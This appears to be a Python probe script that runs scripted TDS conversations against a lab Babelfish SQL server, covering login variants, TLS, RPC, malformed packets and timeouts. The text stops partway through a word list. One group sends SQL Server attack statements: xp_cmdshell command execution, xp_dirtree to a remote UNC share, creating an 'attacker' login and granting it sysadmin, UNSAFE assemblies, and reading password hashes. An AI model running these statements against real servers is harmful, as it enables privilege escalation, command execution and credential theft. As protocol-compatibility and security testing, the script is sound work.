"""Scripted conversations with the Babelfish reference, one JSON file per group.

    python3 probe.py <output directory> [group ...]

Hosts: sql (no TLS), sql-tls (TLS offered), sql-tls-required (TLS forced). The first group,
`seed`, creates the database `northwind` the others use; it is safe to run twice. Groups
run in the order given, all of them when none is named."""

import json
import os
import re
import socket
import ssl
import struct
import sys
import threading
import time

import names
from compile import lone_error, requests, typed
from tds import *  # noqa: F401,F403

USER, PASSWORD = "babelfish_user", "LabTds-2026"
# PROBE_PLAIN names another instance of the same image, to ask it while the first is busy.
PLAIN, TLS, REQ = os.environ.get("PROBE_PLAIN") or "sql", "sql-tls", "sql-tls-required"

GROUPS = {}


def group(fn):
    GROUPS[fn.__name__.removeprefix("g_")] = fn
    return fn


class Run:
    def __init__(self):
        self.done = []

    def conv(self, name, host=PLAIN, **kw):
        c = Conversation(name, host, **kw)
        self.done.append(c)
        return c


def open_plain(run, name, host=PLAIN, encrypt=2, mars=0, **login_kw):
    """Pre-login (clear) and login; the login keywords override the good credentials."""
    c = run.conv(name, host)
    c.request(PRELOGIN, std_prelogin(encrypt=encrypt, mars=mars), label="prelogin")
    kw = {"user": USER, "password": PASSWORD}
    kw.update(login_kw)
    size = kw.pop("size", 4096)
    c.request(LOGIN7, login7(**kw), label="login", size=size, timeout=10)
    return c


def sql(c, text, label=None, version=V74, timeout=10, **kw):
    return c.request(BATCH, batch(text, version=version), label=label or text[:60], timeout=timeout, **kw)


def finish(c, wait=0.5):
    c.drain(wait)
    c.close()


# --------------------------------------------------------------------------------------------
def seed(run, host=PLAIN):
    """The database and the table of the persona, where they are not there yet."""
    c = open_plain(run, "seed", host)
    for text in [
        "IF DB_ID('northwind') IS NULL CREATE DATABASE northwind",
        "USE northwind",
        "IF OBJECT_ID('dbo.shipments') IS NULL CREATE TABLE dbo.shipments (id int primary key, reference nvarchar(32), customer nvarchar(64), status nvarchar(16), shipped datetime)",
        "IF NOT EXISTS (SELECT 1 FROM dbo.shipments) INSERT INTO dbo.shipments VALUES (1, N'NWT-2026-0312', N'Kestrel Analytics', N'delivered', '2026-03-12T09:26:00'), (2, N'NWT-2026-0313', N'Harbour Foods Ltd', N'in transit', '2026-03-13T14:05:00')",
    ]:
        sql(c, text, timeout=60)
    finish(c)


@group
def g_seed(run):
    seed(run)


# --------------------------------------------------------------------------------------------
@group
def g_prelogin(run):
    hosts = [(PLAIN, "plain"), (TLS, "tls"), (REQ, "req")]
    for host, tag in hosts:
        for name, enc in [("off", 0), ("on", 1), ("notsup", 2), ("req", 3), ("cert_off", 0x80),
                          ("cert_on", 0x81), ("bogus", 0x05)]:
            c = run.conv(f"pl_{tag}_{name}", host)
            c.request(PRELOGIN, std_prelogin(encrypt=enc), label="prelogin")
            finish(c, 1.0)
    version = bytes([15, 0, 0x07, 0xD0, 0, 0])
    cases = {
        "mars_on": [(0, version), (1, b"\x02"), (2, b"\x00"), (3, struct.pack("<I", 1)), (4, b"\x01")],
        "version_only": [(0, version)],
        "no_encryption": [(0, version), (2, b"\x00"), (4, b"\x00")],
        "no_options": [],
        "instance_named": [(0, version), (1, b"\x02"), (2, b"SQLEXPRESS\x00")],
        "instance_empty_value": [(0, version), (1, b"\x02"), (2, b"")],
        "fedauth_required": [(0, version), (1, b"\x02"), (6, b"\x01")],
        "nonce_and_trace": [(0, version), (1, b"\x02"), (5, b"\x11" * 36), (7, b"\x22" * 32)],
        "unknown_option": [(0, version), (1, b"\x02"), (9, b"\x01\x02")],
        "reordered": [(4, b"\x00"), (1, b"\x02"), (3, struct.pack("<I", 7)), (2, b"\x00"), (0, version)],
        "duplicate_encryption": [(0, version), (1, b"\x02"), (1, b"\x01")],
        "short_version": [(0, b"\x0f"), (1, b"\x02")],
        "empty_encryption": [(0, version), (1, b"")],
    }
    for name, opts in cases.items():
        c = run.conv(f"pl_{name}")
        c.request(PRELOGIN, prelogin(opts), label="prelogin")
        finish(c, 1.0)
    for host, tag in [(TLS, "tls"), (REQ, "req")]:
        c = run.conv(f"pl_{tag}_no_encryption", host)
        c.request(PRELOGIN, prelogin([(0, version), (2, b"\x00"), (4, b"\x00")]), label="prelogin")
        finish(c, 1.0)
    # A pre-login split into two packets.
    c = run.conv("pl_two_packets")
    payload = std_prelogin(encrypt=2)
    c.send_raw(packet(PRELOGIN, payload[:10], status=0, pid=1) + packet(PRELOGIN, payload[10:], pid=2), label="prelogin")
    c.read_message(label="prelogin")
    finish(c, 1.0)


# --------------------------------------------------------------------------------------------
@group
def g_login(run):
    def attempt(name, host=PLAIN, encrypt=2, wait=2.0, **kw):
        c = open_plain(run, name, host=host, encrypt=encrypt, **kw)
        finish(c, wait)
        return c

    attempt("bad_password", password="wrong-Passw0rd")
    attempt("bad_password_2", password="x")
    attempt("unknown_user", user="nosuchlogin", password="wrong")
    attempt("unknown_user_sa", user="sa", password="sa")
    attempt("unknown_user_long", user="u" * 100, password="p" * 100)
    attempt("empty_password", password="")
    attempt("unknown_user_empty_password", user="nobody", password="")
    attempt("empty_user", user="", password="")
    attempt("empty_user_password", user="", password="secret")
    attempt("postgres_user", user="postgres", password=PASSWORD)
    attempt("upper_user", user="BABELFISH_USER")
    attempt("unknown_database", database="nosuchdb")
    attempt("unknown_database_bad_password", database="nosuchdb", password="wrong")
    attempt("internal_database", database="babelfish_db")
    for db in ["master", "tempdb", "msdb", "model", "northwind", "NorthWind"]:
        attempt(f"database_{db}", database=db)
    attempt("language_french", language="French")
    attempt("language_us_english", language="us_english")
    for name, v in [("70", 0x70000000), ("71", 0x71000000), ("71r1", V71), ("72", V72),
                    ("73a", 0x730A0003), ("73b", V73B), ("74", V74), ("80", 0x08000000),
                    ("75", 0x75000000), ("junk", 0x01020304)]:
        c = run.conv(f"version_{name}")
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
        c.request(LOGIN7, login7(USER, PASSWORD, version=v), label="login")
        if not c.closed:
            c.request(BATCH, batch("SELECT 1 AS n", version=v if v >= V72 else V71), label="select1")
        finish(c, 1.0)
    for size in [0, 100, 512, 4095, 4096, 4097, 8000, 16384, 32767, 32768, 65535, 0x7FFFFFFF]:
        c = run.conv(f"packet_size_{size}")
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
        c.request(LOGIN7, login7(USER, PASSWORD, packet_size=size), label="login", size=min(max(size, 512), 4096))
        if not c.closed:
            c.request(BATCH, batch("SELECT REPLICATE('x', 9000) AS filler"), label="filler")
        finish(c, 1.0)
    attempt("change_password_wrong_old", password="wrong", new_password="N3w-Passw0rd")
    attempt("readonly_intent", type_flags=0x20)
    attempt("odbc_flags", flags2=0x03, flags1=0xE0, type_flags=0x00, flags3=0x00)
    # Features a modern client asks for.
    for name, feats in {
        "feature_session_recovery": [(1, b"")],
        "feature_utf8": [(0x0A, b"")],
        "feature_column_encryption": [(4, b"\x01")],
        "feature_data_classification": [(9, b"\x02")],
        "feature_global_transactions": [(5, b"")],
        "feature_azure_support": [(8, b"")],
        "feature_dns_caching": [(0x0B, b"")],
        "feature_many": [(1, b""), (4, b"\x01"), (5, b""), (9, b"\x02"), (10, b""), (8, b""), (0x0B, b"")],
        "feature_unknown": [(0x7A, b"xyz")],
        "feature_fedauth_token": [(2, b"\x02" + struct.pack("<I", 20) + ucs2("eyJ.eyJ.sig") [:20])],
        "feature_json": [(0x0D, b"\x01")],
        "feature_vector": [(0x0E, b"\x01")],
    }.items():
        attempt(name, features=feats)
    # Integrated security: an NTLM type 1 message.
    ntlm1 = bytes.fromhex("4e544c4d535350000100000007820800000000000000000000000000000000000a00616400000f")
    attempt("sspi_ntlm", user="", password="", flags2=0x83, sspi=ntlm1)
    attempt("sspi_ntlm_with_user", user=USER, password=PASSWORD, flags2=0x83, sspi=ntlm1)
    attempt("sspi_spnego", user="", password="", flags2=0x83, sspi=bytes.fromhex("6006062b0601050502"))
    attempt("integrated_flag_without_token", user="", password="", flags2=0x83)
    attempt("integrated_flag_with_password", flags2=0x83)
    # A second login on the same connection after a failed one.
    c = run.conv("second_login_after_failure")
    c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
    c.request(LOGIN7, login7(USER, "wrong"), label="login")
    if not c.closed:
        c.request(LOGIN7, login7(USER, PASSWORD), label="login2", timeout=3)
    finish(c, 2.0)
    # A login while logged in.
    c = open_plain(run, "login_twice")
    c.request(LOGIN7, login7(USER, PASSWORD), label="login2", timeout=3)
    finish(c, 2.0)


# --------------------------------------------------------------------------------------------
SERVER_PROPERTIES = [
    "ProductVersion", "ProductLevel", "ProductUpdateLevel", "Edition", "EditionID",
    "EngineEdition", "ProductMajorVersion", "ProductMinorVersion", "ProductBuild",
    "ProductBuildType", "MachineName", "ServerName", "InstanceName", "IsClustered",
    "Collation", "LicenseType", "ResourceVersion", "IsIntegratedSecurityOnly",
    "ComputerNamePhysicalNetBIOS", "IsHadrEnabled", "IsFullTextInstalled", "IsSingleUser",
    "SqlCharSet", "SqlSortOrder", "BuildClrVersion", "ProcessID", "Babelfish", "BabelfishVersion",
    "NoSuchProperty",
]


@group
def g_session(run):
    c = open_plain(run, "version_and_identity")
    for text in [
        "SELECT @@VERSION",
        "SELECT @@VERSION AS version",
        "select @@version",
        "SELECT @@SERVERNAME",
        "SELECT @@SERVICENAME",
        "SELECT @@SPID",
        "SELECT @@MICROSOFTVERSION",
        "SELECT @@LANGUAGE",
        "SELECT @@TRANCOUNT",
        "SELECT DB_NAME()",
        "SELECT SUSER_NAME()",
        "SELECT SUSER_SNAME()",
        "SELECT SYSTEM_USER",
        "SELECT USER_NAME()",
        "SELECT CURRENT_USER",
        "SELECT ORIGINAL_LOGIN()",
        "SELECT HOST_NAME(), APP_NAME()",
        "SELECT IS_SRVROLEMEMBER('sysadmin')",
        "SELECT IS_SRVROLEMEMBER('sysadmin') AS is_sysadmin, IS_MEMBER('db_owner') AS is_owner",
        "SELECT 1",
        "SELECT @@VERSION; SELECT @@SERVERNAME",
    ]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "serverproperty")
    for name in SERVER_PROPERTIES:
        sql(c, f"SELECT SERVERPROPERTY('{name}')", label=f"property {name}")
    sql(c, "SELECT SERVERPROPERTY('ProductVersion') AS ProductVersion, SERVERPROPERTY('ProductLevel') AS ProductLevel, SERVERPROPERTY('Edition') AS Edition, SERVERPROPERTY('EngineEdition') AS EngineEdition, SERVERPROPERTY('MachineName') AS MachineName", label="property combined")
    finish(c)

    c = open_plain(run, "catalog")
    for text in [
        "SELECT name FROM sys.databases",
        "SELECT name FROM master..sysdatabases",
        "SELECT name, database_id, create_date FROM sys.databases ORDER BY database_id",
        "SELECT name, type_desc, is_disabled FROM sys.server_principals",
        "SELECT name, password_hash FROM sys.sql_logins",
        "SELECT loginname, sysadmin FROM master..syslogins",
        "SELECT * FROM sys.servers",
        "SELECT name FROM sys.tables",
        "SELECT * FROM INFORMATION_SCHEMA.TABLES",
        "SELECT name, value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell'",
        "SELECT name FROM sys.objects WHERE type = 'X'",
        "SELECT * FROM sys.dm_exec_sessions WHERE session_id = @@SPID",
        "SELECT name FROM master.sys.server_principals WHERE IS_SRVROLEMEMBER('sysadmin', name) = 1",
        "EXEC sp_databases",
        "EXEC sp_helpdb",
        "EXEC sp_tables",
        "EXEC sp_linkedservers",
        "EXEC sp_helplogins",
        "EXEC sp_who",
        "EXEC sp_server_info",
        "EXEC sp_configure",
    ]:
        sql(c, text, timeout=20)
    finish(c)

    c = open_plain(run, "commands")
    for text in [
        "EXEC xp_cmdshell 'whoami'",
        "EXEC master..xp_cmdshell 'id'",
        "EXEC sp_configure 'show advanced options', 1",
        "RECONFIGURE",
        "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE",
        "EXEC xp_dirtree '\\\\192.0.2.10\\share'",
        "EXEC xp_fileexist 'C:\\windows\\win.ini'",
        "EXEC xp_regread 'HKEY_LOCAL_MACHINE', 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion', 'ProductName'",
        "DECLARE @o int; EXEC sp_OACreate 'WScript.Shell', @o OUT",
        "CREATE LOGIN attacker WITH PASSWORD = 'P@ssw0rd!'",
        "ALTER SERVER ROLE sysadmin ADD MEMBER attacker",
        "DROP LOGIN attacker",
        "CREATE ASSEMBLY x FROM 0x4D5A WITH PERMISSION_SET = UNSAFE",
        "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=192.0.2.10;Trusted_Connection=yes;', 'select 1')",
        "BULK INSERT dbo.t FROM 'c:\\x.txt'",
        "EXECUTE AS LOGIN = 'sa'",
    ]:
        sql(c, text, timeout=20)
    finish(c)

    c = open_plain(run, "errors")
    for text in [
        "SELEC 1",
        "SELECT * FROM",
        "SELECT 'abc",
        "FOO BAR",
        "SELECT * FROM nope",
        "SELECT nope FROM sys.databases",
        "SELECT 1/0",
        "EXEC nope_proc",
        "RAISERROR('custom failure', 16, 1)",
        "RAISERROR('informational', 0, 1)",
        "THROW 50001, 'boom', 1",
        "PRINT 'hi from print'",
        "SELECT * FROM sys.databases WHERE",
        "",
        "   ",
        "-- only a comment",
        "WAITFOR DELAY '00:00:01'",
        "SELECT CAST('x' AS int)",
        "DECLARE @x int = 'a'",
        "SELECT 1; SELEC 2",
    ]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "state")
    for text in [
        "SET TEXTSIZE 4096",
        "SET QUOTED_IDENTIFIER ON",
        "SET ANSI_NULLS ON",
        "set quoted_identifier off; set ansi_padding on; set ansi_warnings on",
        "SET TRANSACTION ISOLATION LEVEL READ COMMITTED",
        "SET NOCOUNT ON",
        "SET NOCOUNT OFF",
        "SET LANGUAGE us_english",
        "SET LOCK_TIMEOUT -1",
        "SET ROWCOUNT 0",
        "SET TEXTSIZE 2147483647",
        "SET ARITHABORT ON SET ANSI_NULLS ON SET ANSI_WARNINGS ON",
        "USE northwind",
        "SELECT DB_NAME()",
        "SELECT name FROM sys.tables",
        "SELECT * FROM dbo.shipments",
        "SELECT * FROM shipments ORDER BY id",
        "USE nope",
        "USE [master]",
        "USE master",
        "USE NORTHWIND",
        "BEGIN TRAN",
        "SELECT @@TRANCOUNT",
        "COMMIT",
        "BEGIN TRANSACTION",
        "ROLLBACK",
        "ROLLBACK",
        "COMMIT TRAN",
    ]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "transaction_manager")
    c.request(TM, tm_request(5, b"\x00\x00"), label="tm begin")
    sql(c, "SELECT @@TRANCOUNT", label="trancount after begin")
    c.request(TM, tm_request(7, b"\x00\x00"), label="tm commit")
    c.request(TM, tm_request(5, b"\x02\x00"), label="tm begin read committed")
    c.request(TM, tm_request(8, b"\x00\x00"), label="tm rollback")
    c.request(TM, tm_request(9, b"\x00\x00"), label="tm save")
    finish(c)

    # Reset connection bit on a batch.
    c = open_plain(run, "reset_connection", database="northwind")
    sql(c, "USE master")
    c.send(BATCH, batch("SELECT DB_NAME()"), label="reset select", status_extra=RESET)
    c.read_message(label="reset select")
    finish(c)

    # Large answers split over packets, for framing.
    c = open_plain(run, "large_answer", packet_size=512, size=512)
    sql(c, "SELECT REPLICATE('abcdefgh', 200) AS a, REPLICATE(N'z', 700) AS b", label="large")
    finish(c)


# --------------------------------------------------------------------------------------------
@group
def g_rpc(run):
    c = open_plain(run, "rpc_executesql")
    st = p_nvarchar("", "SELECT @p1 AS a, @p2 AS b")
    decl = p_nvarchar("", "@p1 int, @p2 nvarchar(10)")
    c.request(RPC, rpc(10, [st, decl, p_int("@p1", 7), p_nvarchar("@p2", "seven")]), label="executesql params")
    c.request(RPC, rpc(10, [p_nvarchar("", "SELECT @@VERSION")]), label="executesql version")
    c.request(RPC, rpc("sp_executesql", [p_nvarchar("", "SELECT 1 AS n")]), label="executesql by name")
    c.request(RPC, rpc("sp_executesql", [p_ntext("", "SELECT name FROM sys.databases")]), label="executesql ntext")
    c.request(RPC, rpc(10, [p_nvarchar("", "SELEC 1")]), label="executesql syntax error")
    c.request(RPC, rpc(10, [p_nvarchar("", "SELECT * FROM nope")]), label="executesql missing table")
    c.request(RPC, rpc(10, [p_nvarchar("", "SELECT name FROM sys.databases WHERE name = @n"), p_nvarchar("", "@n sysname"), p_nvarchar("@n", "master")]), label="executesql catalog")
    c.request(RPC, rpc(10, [p_nvarchar("", "PRINT 'x'")]), label="executesql print")
    finish(c)

    c = open_plain(run, "rpc_prepare")
    handle = p_int("", None, status=1)
    c.request(RPC, rpc(11, [handle, p_nvarchar("", "@p1 int"), p_nvarchar("", "SELECT @p1 AS a"), p_int("", 1)]), label="prepare")
    c.request(RPC, rpc(12, [p_int("", 1), p_int("@p1", 5)]), label="execute 1")
    c.request(RPC, rpc(12, [p_int("", 2), p_int("@p1", 6)]), label="execute unknown handle")
    c.request(RPC, rpc(15, [p_int("", 1)]), label="unprepare")
    c.request(RPC, rpc(13, [p_int("", None, status=1), p_nvarchar("", "@p1 int"), p_nvarchar("", "SELECT @p1 AS a"), p_int("@p1", 9)]), label="prepexec")
    c.request(RPC, rpc(15, [p_int("", 99)]), label="unprepare unknown")
    finish(c)

    c = open_plain(run, "rpc_other")
    c.request(RPC, rpc("sp_nope", []), label="unknown procedure")
    c.request(RPC, rpc("sp_databases", []), label="sp_databases")
    c.request(RPC, rpc("sp_tables", []), label="sp_tables")
    c.request(RPC, rpc(99, []), label="procid 99")
    c.request(RPC, rpc(2, [p_int("", None, status=1), p_nvarchar("", "SELECT 1 AS n"), p_int("", None, status=1), p_int("", None, status=1), p_int("", None, status=1)]), label="cursoropen")
    finish(c)


# --------------------------------------------------------------------------------------------
@group
def g_attention(run):
    c = open_plain(run, "attention_waitfor")
    c.send(BATCH, batch("WAITFOR DELAY '00:00:08'"), label="waitfor")
    time.sleep(1.0)
    c.send(ATTENTION, b"", label="attention")
    c.read_message(timeout=12, label="after attention")
    c.drain(2)
    sql(c, "SELECT 1 AS n", label="after")
    finish(c)

    c = open_plain(run, "attention_idle")
    c.send(ATTENTION, b"", label="attention")
    c.read_message(timeout=5, label="idle attention")
    sql(c, "SELECT 1 AS n", label="after")
    finish(c)

    c = open_plain(run, "attention_pipelined")
    c.send_raw(packet(BATCH, batch("SELECT 1 AS n")) + packet(ATTENTION, b""), label="batch+attention")
    c.read_message(timeout=5, label="first")
    c.read_message(timeout=3, label="second")
    finish(c)


# --------------------------------------------------------------------------------------------
@group
def g_malformed(run):
    def one(name, data, wait=4.0, prelude=None, host=PLAIN):
        c = run.conv(name, host)
        if prelude:
            prelude(c)
        c.send_raw(data, label="probe")
        c.drain(wait)
        c.close()

    def after_prelogin(c):
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")

    def after_login(c):
        after_prelogin(c)
        c.request(LOGIN7, login7(USER, PASSWORD), label="login")

    one("http_get", b"GET / HTTP/1.1\r\nHost: sql01\r\nUser-Agent: x\r\n\r\n")
    one("ssh_banner", b"SSH-2.0-OpenSSH_9.9\r\n")
    one("tls_client_hello_first", bytes.fromhex("1603010007010000030303"))
    one("zeros", b"\x00" * 16)
    one("random_bytes", bytes.fromhex("deadbeefcafebabe0102030405060708"))
    one("single_byte", b"\x12")
    one("length_4", packet(PRELOGIN, b"", length=4))
    one("length_8_empty_prelogin", packet(PRELOGIN, b""))
    one("length_huge", packet(PRELOGIN, b"A" * 100, length=0xFFFF))
    one("truncated_header", b"\x12\x01\x00")
    one("unknown_type_first", packet(0x99, b"hello"))
    one("batch_first", packet(BATCH, batch("SELECT 1")))
    one("rpc_first", packet(RPC, rpc(10, [p_nvarchar("", "SELECT 1")])))
    one("attention_first", packet(ATTENTION, b""))
    one("pre_tds7_login", packet(0x02, b"\x00" * 64))
    one("login_without_prelogin", packets(LOGIN7, login7(USER, PASSWORD)))
    one("prelogin_bad_offset", packet(PRELOGIN, b"\x00\x40\x00\x00\x06\xff"))
    one("prelogin_no_terminator", packet(PRELOGIN, b"\x00\x00\x06\x00\x06"))
    one("prelogin_garbage", packet(PRELOGIN, os.urandom(0) + b"\x55" * 40))
    one("second_prelogin", packets(PRELOGIN, std_prelogin(encrypt=2)), prelude=after_prelogin)
    one("batch_before_login", packets(BATCH, batch("SELECT 1")), prelude=after_prelogin)
    one("unknown_type_before_login", packet(0x99, b"hello"), prelude=after_prelogin)
    good = login7(USER, PASSWORD)
    one("login_short", packet(LOGIN7, good[:50]), prelude=after_prelogin)
    one("login_bad_length", packet(LOGIN7, struct.pack("<I", 5000) + good[4:]), prelude=after_prelogin)
    bad_off = bytearray(good)
    bad_off[40:42] = struct.pack("<H", 4000)  # ibUserName past the end
    one("login_bad_offset", packet(LOGIN7, bytes(bad_off)), prelude=after_prelogin)
    one("login_empty", packet(LOGIN7, b""), prelude=after_prelogin)

    one("unknown_type_session", packet(0x55, b"hello"), prelude=after_login)
    one("sspi_in_session", packet(SSPI, b"NTLMSSP\x00"), prelude=after_login)
    one("bulk_in_session", packet(BULK, b"\x00" * 16), prelude=after_login)
    one("prelogin_in_session", packets(PRELOGIN, std_prelogin()), prelude=after_login)
    one("batch_bad_headers", packet(BATCH, struct.pack("<I", 4000) + b"\x00" * 30), prelude=after_login)
    one("batch_empty_payload", packet(BATCH, b""), prelude=after_login)
    one("batch_odd_length", packet(BATCH, all_headers() + b"S\x00E\x00L"), prelude=after_login)
    one("rpc_empty", packet(RPC, b""), prelude=after_login)
    one("tm_garbage", packet(TM, all_headers() + b"\x63\x00"), prelude=after_login)
    one("length_4_session", packet(BATCH, b"", length=4), prelude=after_login)
    one("length_huge_session", packet(BATCH, b"A" * 100, length=0xFFFF), prelude=after_login)

    c = open_plain(run, "ignored_message")
    c.send(BATCH, batch("SELECT 1 AS n"), label="ignored batch", status_extra=IGNORE)
    c.read_message(timeout=3, label="ignored")
    sql(c, "SELECT 2 AS n", label="after")
    finish(c)


# --------------------------------------------------------------------------------------------
@group
def g_timeouts(run):
    threads = []

    def spawn(name, fn, wait=75.0):
        c = run.conv(name)

        def body():
            fn(c)
            c.drain(wait)
            c.close()

        t = threading.Thread(target=body)
        t.start()
        threads.append(t)

    spawn("silent", lambda c: None)
    spawn("partial_header", lambda c: c.send_raw(b"\x12\x01\x00", label="partial"))
    spawn("partial_packet", lambda c: c.send_raw(packet(PRELOGIN, std_prelogin())[:20], label="partial"))
    spawn("after_prelogin", lambda c: c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin"))

    def idle_session(c):
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
        c.request(LOGIN7, login7(USER, PASSWORD), label="login")

    spawn("after_login_idle", idle_session)
    spawn("after_junk_first", lambda c: c.send_raw(packet(0x55, b"hello"), label="junk first"))
    for t in threads:
        t.join()


# --------------------------------------------------------------------------------------------
@group
def g_mars(run):
    c = run.conv("mars_syn_after_login")
    c.request(PRELOGIN, std_prelogin(encrypt=2, mars=1), label="prelogin")
    c.request(LOGIN7, login7(USER, PASSWORD), label="login")
    syn = struct.pack("<BBHIII", 0x53, 0x01, 0, 16, 0, 4)
    c.send_raw(syn, label="smp syn")
    c.drain(4)
    c.close()

    c = run.conv("mars_syn_before_login")
    c.request(PRELOGIN, std_prelogin(encrypt=2, mars=1), label="prelogin")
    c.send_raw(struct.pack("<BBHIII", 0x53, 0x01, 0, 16, 0, 4), label="smp syn")
    c.drain(4)
    c.close()


# --------------------------------------------------------------------------------------------
@group
def g_tls(run):
    def session(name, host, encrypt, mode, login_first=True, **kw):
        c = run.conv(name, host)
        c.request(PRELOGIN, std_prelogin(encrypt=encrypt), label="prelogin")
        if not c.start_tls(mode, **kw):
            finish(c, 2.0)
            return
        c.request(LOGIN7, login7(USER, PASSWORD), label="login")
        sql(c, "SELECT @@VERSION")
        sql(c, "SELECT 1 AS n")
        finish(c)

    session("tls_login_only", TLS, 0, "login_only")
    session("tls_full", TLS, 1, "full")
    session("required_client_off", REQ, 0, "full")
    session("required_client_on", REQ, 1, "full")
    session("required_client_req", REQ, 3, "full")
    for version, name in [(ssl.TLSVersion.TLSv1_2, "tls12"), (ssl.TLSVersion.TLSv1_3, "tls13"),
                          (ssl.TLSVersion.TLSv1_1, "tls11"), (ssl.TLSVersion.TLSv1, "tls10")]:
        session(f"tls_{name}", TLS, 1, "full", minimum=version, maximum=version)

    # Refused logins behind TLS.
    c = run.conv("tls_login_only_bad_password", TLS)
    c.request(PRELOGIN, std_prelogin(encrypt=0), label="prelogin")
    if c.start_tls("login_only"):
        c.request(LOGIN7, login7(USER, "wrong"), label="login")
    finish(c, 2.0)
    c = run.conv("tls_full_bad_password", TLS)
    c.request(PRELOGIN, std_prelogin(encrypt=1), label="prelogin")
    if c.start_tls("full"):
        c.request(LOGIN7, login7(USER, "wrong"), label="login")
    finish(c, 2.0)

    # A client that cannot encrypt, against a server that requires it.
    for enc, name in [(2, "notsup"), (0, "off_without_tls")]:
        c = run.conv(f"required_clear_{name}", REQ)
        c.request(PRELOGIN, std_prelogin(encrypt=enc), label="prelogin")
        c.request(LOGIN7, login7(USER, PASSWORD), label="login", timeout=4)
        finish(c, 2.0)

    # TDS 8.0 style: TLS before pre-login.
    for host, tag in [(TLS, "tls"), (REQ, "req"), (PLAIN, "plain")]:
        c = run.conv(f"strict_{tag}", host)
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
        ctx.set_alpn_protocols(["tds/8.0"])
        inc, out = ssl.MemoryBIO(), ssl.MemoryBIO()
        obj = ctx.wrap_bio(inc, out, server_hostname="sql01")
        try:
            obj.do_handshake()
        except ssl.SSLWantReadError:
            pass
        c.send_raw(out.read(), label="client hello")
        c.drain(4)
        c.close()


# --------------------------------------------------------------------------------------------
# Where the reference draws the line for a packet length it has only been told about.
@group
def g_limits(run):
    for declared in [512, 4096, 4097, 8000, 8192, 16384, 32767, 32768]:
        c = run.conv(f"prelogin_declares_{declared}")
        c.send_raw(packet(PRELOGIN, b"", status=0, length=declared), label="header only")
        c.drain(2.0)
        c.close()
    for declared in [4096, 4097, 8000, 8192, 32767, 32768]:
        c = open_plain(run, f"session_declares_{declared}")
        c.send_raw(packet(BATCH, b"", status=0, length=declared), label="header only")
        c.drain(2.0)
        c.close()
    for declared in [4097, 8000, 8001]:
        c = open_plain(run, f"session8000_declares_{declared}", packet_size=8000, size=4096)
        c.send_raw(packet(BATCH, b"", status=0, length=declared), label="header only")
        c.drain(2.0)
        c.close()


# What every packet type does before the pre-login, between pre-login and login, and whether
# the connection is still usable afterwards.
@group
def g_stages(run):
    body = {
        BATCH: batch("SELECT 1"),
        0x02: b"\x00" * 64,
        RPC: rpc(10, [p_nvarchar("", "SELECT 1")]),
        ATTENTION: b"",
        BULK: b"\x00" * 16,
        FEDAUTH: b"\x00" * 8,
        TM: all_headers() + struct.pack("<H", 5) + b"\x00\x00",
        SSPI: b"NTLMSSP\x00",
        0x55: b"hello",
        0x99: b"hello",
    }
    for ptype, payload in body.items():
        c = run.conv(f"first_{ptype:02x}")
        c.send_raw(packet(ptype, payload), label="junk first")
        c.drain(1.0)
        if not c.closed:
            c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin after junk", timeout=3)
        if not c.closed:
            c.request(LOGIN7, login7(USER, PASSWORD), label="login after junk", timeout=3)
        finish(c)
        c = run.conv(f"between_{ptype:02x}")
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
        c.send_raw(packet(ptype, payload), label="junk between")
        c.drain(1.0)
        if not c.closed:
            c.request(LOGIN7, login7(USER, PASSWORD), label="login after junk", timeout=3)
        finish(c)


# The login record first, and records that do not parse followed by good ones.
@group
def g_recovery(run):
    c = run.conv("login_first_then_prelogin")
    c.send_raw(packets(LOGIN7, login7(USER, PASSWORD)), label="login first")
    c.drain(1.0)
    if not c.closed:
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin after junk", timeout=3)
    if not c.closed:
        c.request(LOGIN7, login7(USER, PASSWORD), label="login after junk", timeout=3)
    finish(c)
    for name, bad in [("bad_offset", b"\x00\x40\x00\x00\x06\xff"), ("no_terminator", b"\x00\x00\x06\x00\x06"),
                      ("empty", b"")]:
        c = run.conv(f"prelogin_{name}_then_good")
        c.send_raw(packet(PRELOGIN, bad), label="bad prelogin")
        c.drain(1.0)
        if not c.closed:
            c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin after junk", timeout=3)
        if not c.closed:
            c.request(LOGIN7, login7(USER, PASSWORD), label="login after junk", timeout=3)
        finish(c)
    good = login7(USER, PASSWORD)
    bad_off = bytearray(good)
    bad_off[40:42] = struct.pack("<H", 4000)
    for name, bad in [("short", good[:50]), ("empty", b""), ("bad_offset", bytes(bad_off)),
                      ("bad_length", struct.pack("<I", 5000) + good[4:])]:
        c = run.conv(f"login_{name}_then_good")
        c.request(PRELOGIN, std_prelogin(encrypt=2), label="prelogin")
        c.send_raw(packet(LOGIN7, bad), label="bad login")
        c.drain(1.0)
        if not c.closed:
            c.request(LOGIN7, login7(USER, PASSWORD), label="login after junk", timeout=3)
        finish(c)


# A request that really runs for a while, cancelled by an attention.
@group
def g_long(run):
    for name, text in [("pg_sleep", "SELECT pg_sleep(4)"),
                       ("cross_join", "SELECT COUNT_BIG(*) FROM sys.all_columns a CROSS JOIN sys.all_columns b")]:
        c = open_plain(run, f"long_{name}")
        started = time.monotonic()
        c.send(BATCH, batch(text), label=name)
        time.sleep(1.0)
        c.send(ATTENTION, b"", label="attention")
        c.read_message(timeout=60, label="after attention")
        c.event("elapsed", ms_total=int((time.monotonic() - started) * 1000))
        c.drain(2)
        sql(c, "SELECT 1 AS n", label="after", timeout=60)
        finish(c)

# --------------------------------------------------------------------------------------------
# Words of T-SQL and of PostgreSQL that a statement can start with or that SELECT can name.
WORDS = """add all alter analyse analyze and any array as asc asymmetric authorization backup
